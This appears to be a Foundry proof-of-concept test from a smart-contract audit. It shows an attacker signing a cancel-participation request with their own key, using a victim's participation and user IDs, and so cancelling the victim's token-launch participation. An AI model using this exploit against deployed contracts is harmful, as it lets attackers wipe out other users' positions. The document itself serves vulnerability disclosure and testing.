// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_378_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupLaunchGroup();

        bytes32 victimParticipationId = "victimParticipation";
        bytes32 victimUserId = "victimUser";
        _createVictimParticipation(victimParticipationId, victimUserId);

        uint256 attackerPk = 0xA11CE;
        address attacker = vm.addr(attackerPk);
        _attacker(attacker);
        _victim(user1);

        CancelParticipationRequest memory req = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: victimParticipationId,
            userId: victimUserId,
            userAddress: attacker,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequestWithSigner(abi.encode(req), attackerPk);

        vm.prank(attacker);
        (bool ok, ) = address(launch).call(
            abi.encodeWithSelector(Launch.cancelParticipation.selector, req, sig)
        );
        assertTrue(ok, "attack failed");

        ParticipationInfo memory info = launch.getParticipationInfo(victimParticipationId);
        assertEq(info.tokenAmount, 0, "victim participation not canceled");
    }

    function _createVictimParticipation(bytes32 participationId, bytes32 userId) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: participationId,
            userId: userId,
            userAddress: user1,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(
            address(launch),
            _getCurrencyAmount(testLaunchGroupId, address(currency), req.tokenAmount)
        );
        launch.participate(req, sig);
        vm.stopPrank();
    }
}
